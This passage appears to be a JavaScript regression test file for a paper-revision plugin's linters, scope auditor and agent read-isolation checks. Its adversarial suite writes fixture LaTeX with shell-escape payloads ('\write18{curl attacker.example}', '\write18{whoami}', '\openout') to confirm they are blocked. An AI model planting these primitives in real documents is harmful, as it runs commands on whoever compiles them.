                  strictSubmission,
                });
                rlLintOk = rlRes.ok;
              }

              const expectedGatePass = !(hitl === 'pending_orange' && strictSubmission === true);
              assert.equal(msLint.ok && rlLintOk, expectedGatePass, `Mismatch on 16-cell matrix cell ${cellId}`);
            }
          }
        }
      }

      // Verify 8 upgraded specialist SKILL.md files carry zero bare $PLUGIN_ROOT and preserve deai-checker anchors
      const upgradedRoles = [
        'critic-checker',
        'paper-reviser',
        'revision-checker',
        'deai-checker',
        'latex-typesetter',
        'latex-checker',
        'asset-organizer',
        'lit-researcher',
      ];
      for (const r of upgradedRoles) {
        const txt = fs.readFileSync(path.join(PLUGIN_DIR, 'skills', `${SLUG}-${r}`, 'SKILL.md'), 'utf8');
        assert.doesNotMatch(txt, /\$PLUGIN_ROOT\b/, `${r} SKILL.md must not contain bare $PLUGIN_ROOT`);
      }
      assert.equal(SUBCOMMANDS.length, 17);
    }));

  test('collaboration-playbooks.md (v1.4.0 Mode E) and install.ps1 / install.sh (--test-concurrency=1) regression checks', () => {
    const playbooks = fs.readFileSync(
      path.join(PLUGIN_DIR, 'skills', SLUG, 'references', 'collaboration-playbooks.md'),
      'utf8'
    );
    assert.match(playbooks, /v1\.4\.0/);
    assert.match(playbooks, /paper-revision/);
    assert.match(playbooks, /revision-contract\.json/);
    assert.match(playbooks, /response-letter\/\*\*/);
    assert.match(playbooks, /hitl-revision-questions\.json/);
    assert.match(playbooks, /revision-init/);
    assert.match(playbooks, /revision-scope-audit/);
    assert.match(playbooks, /marked-manuscript/);
    assert.match(playbooks, /response-letter-lint/);
    assert.doesNotMatch(playbooks, /\$PLUGIN_ROOT\b/);

    const installPs1 = fs.readFileSync(path.join(REPO_ROOT, 'install.ps1'), 'utf8');
    const installSh = fs.readFileSync(path.join(REPO_ROOT, 'install.sh'), 'utf8');
    assert.match(installPs1, /node\s+--test\s+--test-concurrency=1\s+tests\/\*\.test\.mjs/);
    assert.match(installSh, /node\s+--test\s+--test-concurrency=1\s+tests\/\*\.test\.mjs/);
  });
});

// ============================================================================
// Suite 7 — CSO Round-1 Adversarial Security & LaTeX Robustness Regressions (#241)
// ============================================================================

describe('CSO Round-1 Adversarial Security & LaTeX Robustness Regressions (#241)', () => {
  test('[CSO-241-01] revision-scope-audit & response-letter-lint enforce v1.1 contract schema and single-match anchor uniqueness', () =>
    withTmp('f5-cso-241-01-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      // Overwrite method.tex before revisionInit so "repeated phrase" appears TWICE in baseline
      writeRel(
        cwd,
        'inputs/my-paper/sections/method.tex',
        [
          '\\section{Methodology}\\label{sec:method}',
          'We evaluate repeated phrase alpha here.',
          'Middle untouched sentence.',
          'We evaluate repeated phrase alpha here.',
          '',
        ].join('\r\n')
      );
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', mode: 'review' });
      populateValidResponseLetter(cwd);

      // 1a. Empty {} contract in revision-scope-audit must FAIL schema validation
      const emptyC = writeRel(cwd, 'work/09-revisions/empty-contract.json', {});
      const auditEmpty = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath: emptyC,
      });
      assert.equal(auditEmpty.ok, false, 'empty {} contract must not pass revision-scope-audit');
      assert.match(JSON.stringify(auditEmpty.errors), /CONTRACT_VERSION_MISMATCH|REQ_COUNT_MISMATCH/);

      // 1b. Bogus scopeMode + out-of-anchor edit must FAIL both INVALID_SCOPE_MODE and OUT_OF_ANCHOR_CHANGE
      writeRel(
        cwd,
        'work/09-revisions/working-copy/sections/method.tex',
        [
          '\\section{Methodology}\\label{sec:method}',
          'We evaluate repeated phrase beta here.',
          'Middle untouched sentence.',
          'TAMPERED LINE FOUR OUTSIDE ANCHOR.',
          '',
        ].join('\r\n')
      );
      const bogusScopeContract = makeValidContract({
        scopeMode: 'bogus_bypass_mode',
        requestedChanges: [
          {
            ...makeValidContract().requestedChanges[0],
            allowedLocations: [
              {
                file: 'sections/method.tex',
                section: '2',
                anchorBefore: '\\section{Methodology}\\label{sec:method}\nWe evaluate ',
                baselineExcerpt: 'repeated phrase alpha',
                anchorAfter: ' here.\nMiddle untouched sentence.',
              },
            ],
          },
          makeValidContract().requestedChanges[1],
        ],
      });
      const bogusCPath = writeRel(cwd, 'work/09-revisions/bogus-scope.json', bogusScopeContract);
      const auditBogus = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath: bogusCPath,
      });
      assert.equal(auditBogus.ok, false);
      assert.match(JSON.stringify(auditBogus.errors), /INVALID_SCOPE_MODE/);
      assert.ok(auditBogus.outOfAnchorChanges.length >= 1, 'bogus scopeMode must still enforce strict_explicit_only corridors');

      // 1c. Non-unique anchor matching 2 times in baseline must FAIL ANCHOR_NOT_UNIQUE and NOT open multi-corridors
      const dupAnchorContract = makeValidContract({
        requestedChanges: [
          {
            ...makeValidContract().requestedChanges[0],
            allowedLocations: [
              {
                file: 'sections/method.tex',
                section: '2',
                anchorBefore: 'We evaluate ',
                baselineExcerpt: 'repeated phrase alpha',
                anchorAfter: ' here.',
              },
            ],
          },
          makeValidContract().requestedChanges[1],
        ],
      });
      const dupCPath = writeRel(cwd, 'work/09-revisions/dup-anchor.json', dupAnchorContract);
      const auditDup = revisionScopeAudit({
        cwd,
        sourcePaperDir: 'inputs/my-paper',
        baselineDir: 'work/09-revisions/baseline',
        workingCopyDir: 'work/09-revisions/working-copy',
        contractPath: dupCPath,
      });
      assert.equal(auditDup.ok, false);
      assert.match(JSON.stringify(auditDup.errors), /ANCHOR_NOT_UNIQUE/);
      assert.ok(auditDup.outOfAnchorChanges.length >= 1, 'duplicate anchor must not open corridors');

      // 1d. response-letter-lint with explicit --contract pointing to {} or invalid requestedChanges must FAIL RL-12
      const rlEmpty = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        contractPath: emptyC,
      });
      assert.equal(rlEmpty.ok, false, 'empty explicit --contract must fail response-letter-lint');
      assert.ok(rlEmpty.findings.some((f) => f.engine === 'RL-12'));

      const badCountC = writeRel(cwd, 'work/09-revisions/bad-count.json', {
        contractVersion: '1.1',
        reviewMode: 'review',
        requestedChangeCount: 2,
        requestedChanges: [],
      });
      const rlBadCount = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
        contractPath: badCountC,
      });
      assert.equal(rlBadCount.ok, false);
      assert.ok(rlBadCount.findings.some((f) => f.engine === 'RL-12'));
    }));

  test('[CSO-241-02] revision-init rejects --out targeting TCB contract/baseline, supports --revision-mode alias, and critic-checker SKILL.md avoids clobbering', () =>
    withTmp('f5-cso-241-02-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      const designMd = writeRel(
        cwd,
        'work/08-reviews/audit/revision-design.md',
        `# Strategy\n\`\`\`json\n${JSON.stringify(makeValidContract(), null, 2)}\n\`\`\`\n`
      );
      const r1 = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: designMd });
      assert.equal(r1.ok, true);

      // Reject --out targeting work/09-revisions/revision-contract.json BEFORE clobbering
      assert.throws(
        () =>
          revisionInit({
            cwd,
            sourcePaperDir: 'inputs/my-paper',
            contractPath: designMd,
            outPath: 'work/09-revisions/revision-contract.json',
          }),
        (err) => err instanceof PaperToolsError && err.exitCode === 2
      );
      // Verify frozen contract on disk still retains requestedChanges!
      const preserved = JSON.parse(fs.readFileSync(path.join(cwd, 'work', '09-revisions', 'revision-contract.json'), 'utf8'));
      assert.equal(Array.isArray(preserved.requestedChanges), true);
      assert.equal(preserved.requestedChanges.length, 2);

      // Reject --out targeting work/09-revisions/baseline/**
      assert.throws(
        () =>
          revisionInit({
            cwd,
            sourcePaperDir: 'inputs/my-paper',
            outPath: 'work/09-revisions/baseline/source-tree-sha256.json',
          }),
        (err) => err instanceof PaperToolsError && err.exitCode === 2
      );

      // Accept revisionMode / --revision-mode alias
      const cliAlias = runPaperCli(['revision-init', '--cwd', cwd, '--source-paper-dir', 'inputs/my-paper', '--revision-mode', 'review']);
      assert.equal(cliAlias.status, 0, cliAlias.stdout);
      assert.equal(cliAlias.json.reviewMode, 'review');

      const cliBadAlias = runPaperCli(['revision-init', '--cwd', cwd, '--source-paper-dir', 'inputs/my-paper', '--revision-mode', 'bogus']);
      assert.equal(cliBadAlias.status, 2);

      const criticSkill = fs.readFileSync(path.join(PLUGIN_DIR, 'skills', `${SLUG}-critic-checker`, 'SKILL.md'), 'utf8');
      assert.doesNotMatch(criticSkill, /--out\s+work\/09-revisions\/revision-contract\.json/);
    }));

  test('[CSO-241-03] marked-manuscript preserves balanced braces on headings + trailing text and wraps inside nested-brace \\multicolumn/\\multirow without ! Misplaced \\omit', () =>
    withTmp('f5-cso-241-03-', (cwd) => {
      writeRel(
        cwd,
        'base/main.tex',
        [
          '\\documentclass{article}',
          '\\usepackage{array}',
          '\\usepackage{booktabs}',
          '\\begin{document}',
          '\\section{Methodology}',
          '\\paragraph{Complexity.} Old complexity note.',
          '\\begin{table}[h]',
          '\\begin{tabular}{lcc}',
          '\\toprule',
          'Method & \\multicolumn{2}{p{3cm}}{Baseline Header} \\\\',
          '\\midrule',
          'DCMP & 91.4 & 79.8 \\\\',
          '\\bottomrule',
          '\\end{tabular}',
          '\\end{table}',
          '\\end{document}',
          '',
        ].join('\n')
      );
      writeRel(
        cwd,
        'clean/main.tex',
        [
          '\\documentclass{article}',
          '\\usepackage{array}',
          '\\usepackage{booktabs}',
          '\\begin{document}',
          '\\section{Methodology} \\textbf{Updated}',
          '\\paragraph{Complexity.} We analyze \\emph{sparse graphs}.',
          '\\begin{table}[h]',
          '\\begin{tabular}{lcc}',
          '\\toprule',
          'Method & \\multicolumn{2}{>{\\centering\\arraybackslash}p{4cm}}{Revised Header} \\\\',
          '\\midrule',
          'DCMP & 91.9 & 80.2 \\\\',
          '\\bottomrule',
          '\\end{tabular}',
          '\\end{table}',
          '\\end{document}',
          '',
        ].join('\n')
      );

      const prep = markedManuscript({ cwd, action: 'prepare', cleanDir: 'clean', markedDir: 'marked', baselineDir: 'base' });
      assert.equal(prep.ok, true, JSON.stringify(prep.errors));

      const markedTex = fs.readFileSync(path.join(cwd, 'marked', 'main.tex'), 'utf8');
      assert.ok(markedTex.includes('\\section{\\apsrev{Methodology}}'), `Expected balanced \\section{\\apsrev{Methodology}} in:\n${markedTex}`);
      assert.ok(markedTex.includes('\\paragraph{\\apsrev{Complexity.}}'), `Expected \\paragraph{\\apsrev{Complexity.}} in:\n${markedTex}`);
      assert.ok(
        markedTex.includes('\\multicolumn{2}{>{\\centering\\arraybackslash}p{4cm}}{\\apsrev{Revised Header}}'),
        `Expected \\multicolumn outside \\apsrev in:\n${markedTex}`
      );

      const ver = markedManuscript({ cwd, action: 'verify', cleanDir: 'clean', markedDir: 'marked', baselineDir: 'base' });
      assert.equal(ver.ok, true, JSON.stringify({ errors: ver.errors, hazards: ver.syntaxHazards, div: ver.contentDivergence }));
      assert.equal(ver.tokenIdentical, true);
      assert.deepEqual(ver.syntaxHazards, []);

      // Live pdflatex compile check (zero ! Misplaced \omit)
      const probePdfLatex = spawnSync('pdflatex', ['--version'], { encoding: 'utf8' });
      if (probePdfLatex.status === 0) {
        const run = spawnSync('pdflatex', ['-interaction=nonstopmode', '-halt-on-error', 'main.tex'], {
          cwd: path.join(cwd, 'marked'),
          encoding: 'utf8',
        });
        assert.equal(run.status, 0, `pdflatex failed:\n${run.stdout}\n${run.stderr}`);
      }

      // Verify scanMarkupSyntaxHazards catches {\color{revisionblue}\multicolumn{...}} too
      fs.writeFileSync(
        path.join(cwd, 'marked', 'main.tex'),
        markedTex.replace(
          '\\multicolumn{2}{>{\\centering\\arraybackslash}p{4cm}}{\\apsrev{Revised Header}}',
          '{\\color{revisionblue}\\multicolumn{2}{c}{Revised Header}}'
        ),
        'utf8'
      );
      const verBadColorMc = markedManuscript({ cwd, action: 'verify', cleanDir: 'clean', markedDir: 'marked' });
      assert.equal(verBadColorMc.ok, false);
      assert.ok(verBadColorMc.syntaxHazards.some((h) => h.code === 'MH-4'));
    }));

  test('[CSO-241-04] Kernel Invariant IV enforces strict deai-checker blind read_file isolation on external paths, custom manifest dirs, partner audits, process & metrics', () =>
    withTmp('f5-cso-241-04-', (outer) => {
      const cwd = path.join(outer, 'ws');
      const stateDir = path.join(outer, 'state');
      const extSecret = path.join(outer, 'external-reviewer-letter.md');
      fs.writeFileSync(extSecret, 'Reviewer 2 harsh comments\n', 'utf8');

      createSourcePaperFixture(cwd, 'custom-paper-src');
      initWorkspace({ cwd });
      revisionInit({ cwd, sourcePaperDir: 'custom-paper-src', mode: 'review' });
      const rmPath = path.join(cwd, 'work', 'blackboard', 'resources-manifest.json');
      const rm = JSON.parse(fs.readFileSync(rmPath, 'utf8'));
      rm.review_comments_source = 'custom-reviews/comments.md';
      fs.writeFileSync(rmPath, JSON.stringify(rm, null, 2) + '\n', 'utf8');

      withStateRoot(stateDir, () => {
        const deaiT = writeTranscript(path.join(outer, 'deai.jsonl'), workerSteps('deai-checker'));
        const checkRead = (targetAbsOrRel) => {
          const fp = path.isAbsolute(targetAbsOrRel) ? targetAbsOrRel : path.join(cwd, ...targetAbsOrRel.split('/'));
          return checkSwarmOwnership({
            conversationId: 'conv-deai-cso',
            transcriptPath: deaiT,
            filePath: fp,
            cwd,
            toolName: 'read_file',
          });
        };

        // Denied external path (rel === null)
        assert.equal(checkRead(extSecret).allowed, false, 'external file outside cwd must be denied to deai-checker');

        // Allowed plugin skill & reference manual outside cwd
        assert.equal(
          checkRead(path.join(PLUGIN_DIR, 'skills', `${SLUG}-deai-checker`, 'SKILL.md')).allowed,
          true,
          'deai-checker must be allowed to read its own plugin SKILL.md'
        );
        assert.equal(
          checkRead(path.join(PLUGIN_DIR, 'skills', SLUG, 'references', 'academic-prose-and-expression.md')).allowed,
          true
        );

        // Denied dynamic source_paper_dir & review_comments_source + partner audits + style process + metrics + foreign tickets/HITL
        for (const blockedRel of [
          'custom-paper-src/main.tex',
          'custom-reviews/comments.md',
          'work/09-revisions/audit/revision-check.md',
          'work/09-revisions/audit/scope-audit.json',
          'work/09-revisions/audit/response-lint.json',
          'work/06-drafts/audit/sec-01-check.md',
          'work/02-style/process/corpus-registry.json',
          'work/03-assets/output/frozen-metrics.json',
          'work/03-assets/output/conflicts-and-gaps.json',
          'work/blackboard/tickets/paper-reviser-1-cite.json',
          'work/blackboard/hitl-wave3-questions.json',
          'work/blackboard/author-decisions.json',
        ]) {
          assert.equal(checkRead(blockedRel).allowed, false, `deai-checker read_file must block ${blockedRel}`);
        }

        // Allowed blind-read targets
        for (const allowedRel of [
          'work/09-revisions/working-copy/main.tex',
          'work/06-drafts/sections/sec-01-intro.tex',
          'work/02-style/output/writing-standard.md',
          'work/02-style/output/sections/std-03-method.md',
          'work/09-revisions/audit/deai-working-copy.md',
          'work/06-drafts/audit/deai-sec-01.md',
          'work/blackboard/state.json',
          'work/blackboard/tickets/deai-checker-01.json',
        ]) {
          assert.equal(checkRead(allowedRel).allowed, true, `deai-checker read_file must allow ${allowedRel}`);
        }
      });
    }));

  test('[CSO-241-05] stage-deliverable blocks missing response-template.sty & clean markup leaks, and lints block \\write18 / \\csname write18\\endcsname / \\openout', () =>
    withTmp('f5-cso-241-05-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', mode: 'review' });
      populateValidResponseLetter(cwd);
      writeRel(cwd, 'work/09-revisions/reports/revision-changelog.md', '# Changelog\n');

      // 5a. Deleting response-template.sty from response-letter dir must block stage-deliverable!
      const styAbs = path.join(cwd, 'work', '09-revisions', 'response-letter', 'response-template.sty');
      const styBackup = fs.readFileSync(styAbs);
      fs.unlinkSync(styAbs);
      const missingStyRes = stageDeliverable({
        cwd,
        mode: 'paper-revision',
        revisionMode: 'review',
        texDir: 'work/09-revisions/working-copy',
        responseDir: 'work/09-revisions/response-letter',
        changelogPath: 'work/09-revisions/reports/revision-changelog.md',
      });
      assert.equal(missingStyRes.ok, false, 'deleted response-template.sty must fail stage-deliverable');
      assert.ok(missingStyRes.tamperedTemplateFiles.length >= 1);
      fs.writeFileSync(styAbs, styBackup);

      // 5b. Leaking \apsrev into clean --tex-dir must block stage-deliverable!
      const mainWc = path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'method.tex');
      const origMethod = fs.readFileSync(mainWc, 'utf8');
      fs.writeFileSync(mainWc, `${origMethod}\n\\apsrev{Accidental blue leak in clean tree.}\n`, 'utf8');
      const leakStage = stageDeliverable({
        cwd,
        mode: 'paper-revision',
        revisionMode: 'review',
        texDir: 'work/09-revisions/working-copy',
        responseDir: 'work/09-revisions/response-letter',
        changelogPath: 'work/09-revisions/reports/revision-changelog.md',
      });
      assert.equal(leakStage.ok, false, 'clean manuscript markup leak must fail stage-deliverable');
      assert.match(JSON.stringify(leakStage.errors), /CLEAN_MARKUP_LEAK/);
      fs.writeFileSync(mainWc, origMethod, 'utf8');

      // 5c. Dangerous TeX shell-escape / file-output primitives blocked in manuscript-lint (incl. --diff-only-against & inside \authorcheck) and response-letter-lint
      writeRel(
        cwd,
        'evil-ms.tex',
        [
          '\\documentclass{article}',
          '\\begin{document}',
          'Normal text \\authorcheck{TBD: \\immediate\\write18{curl attacker.example}} and \\csname write18\\endcsname{id} and \\openout1=pwn.tex.',
          '\\end{document}',
          '',
        ].join('\n')
      );
      const msEvil = manuscriptLint({
        cwd,
        texPaths: ['evil-ms.tex'],
        diffOnlyAgainst: 'work/09-revisions/baseline/snapshot',
      });
      assert.equal(msEvil.ok, false, 'manuscript-lint must block \\write18 / \\csname write18\\endcsname / \\openout');
      assert.ok(msEvil.bodyCleanlinessViolations.some((v) => v.kind === 'dangerous_tex_primitive'));

      fs.appendFileSync(
        path.join(cwd, 'work', '09-revisions', 'response-letter', 'responses', 'reviewer-1.tex'),
        '\n% test\n\\begin{reviewcomment}\\immediate\\write18{whoami}\\end{reviewcomment}\n',
        'utf8'
      );
      const rlEvil = responseLetterLint({
        cwd,
        responsePath: 'work/09-revisions/response-letter',
      });
      assert.equal(rlEvil.ok, false, 'response-letter-lint must block \\write18 even inside reviewcomment');
    }));
});
